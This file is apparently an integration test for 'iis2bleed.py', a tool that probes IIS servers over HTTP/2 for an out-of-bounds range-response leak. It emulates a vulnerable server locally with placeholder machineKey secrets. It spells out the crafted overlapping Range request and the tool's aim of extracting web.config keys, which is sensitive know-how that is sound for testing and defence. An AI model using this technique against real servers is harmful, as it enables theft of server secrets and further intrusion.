import json
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
from pathlib import Path

import h2.config
import h2.connection
import h2.events
import trustme


ROOT = Path(__file__).parents[1]
SCRIPT = ROOT / "iis2bleed.py"
VEHICLE = b"V" * 4096
BOUNDARY = b"integration-boundary"


def multipart_part(content_range, data):
    return (
        b"--" + BOUNDARY + b"\r\n"
        b"Content-Type: application/octet-stream\r\n"
        b"Content-Range: bytes " + content_range + b"\r\n\r\n"
        + data + b"\r\n"
    )


def vulnerable_body(n):
    secret = (
        b'<configuration><machineKey validationKey="'
        + b"A" * 40
        + b'" decryptionKey="'
        + b"B" * 32
        + b'"></machineKey></configuration>'
    )
    tail = secret.ljust(n, b"T")
    public = VEHICLE[n:]
    return (
        multipart_part(f"{n}-{len(VEHICLE) - 1}/{len(VEHICLE)}".encode(), public)
        + multipart_part(f"{n}-{n - 2}/{len(VEHICLE)}".encode(), public + tail)
        + b"--" + BOUNDARY + b"--\r\n"
    )


class H2Fixture:
    def __init__(self, vulnerable=True, ssl_context=None):
        self.vulnerable = vulnerable
        self.ssl_context = ssl_context
        self.listener = socket.socket()
        self.listener.bind(("127.0.0.1", 0))
        self.listener.listen(1)
        self.port = self.listener.getsockname()[1]
        self.error = None
        self.thread = threading.Thread(target=self.serve, daemon=True)

    def start(self):
        self.thread.start()

    def join(self):
        self.thread.join(timeout=10)
        self.listener.close()
        if self.thread.is_alive():
            raise AssertionError("HTTP/2 fixture did not stop")
        if self.error:
            raise self.error

    @staticmethod
    def respond(connection, stream_id, status, body=b"", content_type=None):
        headers = [
            (":status", str(status)),
            ("content-length", str(len(body))),
        ]
        if content_type:
            headers.append(("content-type", content_type))
        connection.send_headers(stream_id, headers)
        connection.send_data(stream_id, body, end_stream=True)

    def serve(self):
        try:
            client, _address = self.listener.accept()
            if self.ssl_context:
                client = self.ssl_context.wrap_socket(
                    client, server_side=True)
            client.settimeout(10)
            config = h2.config.H2Configuration(
                client_side=False, header_encoding="utf-8")
            connection = h2.connection.H2Connection(config=config)
            connection.initiate_connection()
            client.sendall(connection.data_to_send())
            while True:
                try:
                    data = client.recv(65536)
                except TimeoutError:
                    break
                if not data:
                    break
                for event in connection.receive_data(data):
                    if isinstance(event, h2.events.RequestReceived):
                        headers = dict(event.headers)
                        path = headers[":path"]
                        range_header = headers.get("range")
                        if path == "/vehicle" and not range_header:
                            self.respond(connection, event.stream_id, 200, VEHICLE)
                        elif path == "/WEB~1.CON":
                            self.respond(connection, event.stream_id, 404)
                        elif (self.vulnerable and path == "/vehicle"
                              and range_header == "bytes=4096-,256-"):
                            body = vulnerable_body(256)
                            self.respond(
                                connection,
                                event.stream_id,
                                206,
                                body,
                                "multipart/byteranges; boundary=integration-boundary",
                            )
                        elif path == "/vehicle" and range_header:
                            self.respond(
                                connection, event.stream_id, 206, b"",
                                "application/octet-stream")
                        else:
                            self.respond(connection, event.stream_id, 200)
                    elif isinstance(event, h2.events.DataReceived):
                        connection.acknowledge_received_data(
                            event.flow_controlled_length, event.stream_id)
                pending = connection.data_to_send()
                if pending:
                    client.sendall(pending)
            client.close()
        except Exception as error:
            self.error = error


fixture = H2Fixture()
fixture.start()
with tempfile.TemporaryDirectory() as temp_dir:
    temp = Path(temp_dir)
    report_path = temp / "report.json"
    leak_path = temp / "leak.bin"
    region_path = temp / "region.txt"
    command = [
        sys.executable,
        str(SCRIPT),
        f"http://127.0.0.1:{fixture.port}/",
        "--vehicle", "/vehicle",
        "--shortname", "WEB~1.CON",
        "--json", str(report_path),
        "--save-leak", str(leak_path),
        "--save-file", str(region_path),
    ]
    process = subprocess.run(
        command, capture_output=True, text=True, timeout=20)
    if process.returncode != 0:
        raise AssertionError(
            f"CLI failed ({process.returncode})\nSTDOUT:\n{process.stdout}"
            f"\nSTDERR:\n{process.stderr}")

    report = json.loads(report_path.read_text(encoding="utf-8"))
    assert report["vulnerable_signature"] is True
    assert report["target_marker_observed"] is True
    assert report["rce_ready"] is False
    assert len(report["samples"]) == 1
    assert report["samples"][0]["n"] == 256
    assert report["samples"][0]["out_of_bounds_tail_length"] == 256
    assert {finding["name"] for finding in report["findings"]} >= {
        "machineKeyElement", "validationKey", "decryptionKey", "web.config",
    }
    assert report["machine_key_assessments"][0][
        "explicit_key_pair_candidate"] is True
    assert report["machine_key_assessments"][0]["rce_ready"] is False

    saved_tail = Path(report["samples"][0]["saved_tail"])
    saved_region = Path(report["samples"][0]["saved_file"])
    assert saved_tail.is_file() and saved_tail.stat().st_size == 256
    assert saved_region.is_file()
    assert "<configuration>" in saved_region.read_text(encoding="utf-8")
    assert "EXPOSED" not in process.stdout
    assert "VULNERABLE" in process.stdout

fixture.join()

# Probe-only mode must report success through the process exit code.
probe_fixture = H2Fixture()
probe_fixture.start()
probe_process = subprocess.run(
    [
        sys.executable,
        str(SCRIPT),
        f"http://127.0.0.1:{probe_fixture.port}/",
        "--probe",
    ],
    capture_output=True,
    text=True,
    timeout=20,
)
probe_fixture.join()
assert probe_process.returncode == 0
assert "HTTP/2 active" in probe_process.stdout

# HTTP 206 without an exact wrapped multipart range is not a finding.
fixed_fixture = H2Fixture(vulnerable=False)
fixed_fixture.start()
with tempfile.TemporaryDirectory() as temp_dir:
    report_path = Path(temp_dir) / "fixed.json"
    fixed_process = subprocess.run(
        [
            sys.executable,
            str(SCRIPT),
            f"http://127.0.0.1:{fixed_fixture.port}/",
            "--vehicle", "/vehicle",
            "--shortname", "WEB~1.CON",
            "--json", str(report_path),
        ],
        capture_output=True,
        text=True,
        timeout=20,
    )
    fixed_report = json.loads(report_path.read_text(encoding="utf-8"))
fixed_fixture.join()
assert fixed_process.returncode == 1
assert fixed_report["vulnerable_signature"] is False
assert fixed_report["samples"] == []
assert "0x exact wrapped" in fixed_process.stdout

# TLS/ALPN negotiation works through the HTTPS path as well.
with tempfile.TemporaryDirectory() as temp_dir:
    temp = Path(temp_dir)
    authority = trustme.CA()
    certificate = authority.issue_cert("localhost")
    cert_path = temp / "server.pem"
    key_path = temp / "server.key"
    certificate.cert_chain_pems[0].write_to_path(cert_path)
    certificate.private_key_pem.write_to_path(key_path)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(cert_path, key_path)
    context.set_alpn_protocols(["h2"])

    tls_fixture = H2Fixture(ssl_context=context)
    tls_fixture.start()
    tls_process = subprocess.run(
        [
            sys.executable,
            str(SCRIPT),
            f"https://localhost:{tls_fixture.port}/",
            "--probe",
            "--insecure",
        ],
        capture_output=True,
        text=True,
        timeout=20,
    )
    tls_fixture.join()
    assert tls_process.returncode == 0
    assert "HTTP/2 active" in tls_process.stdout

print("end-to-end HTTP/2 integration test passed")
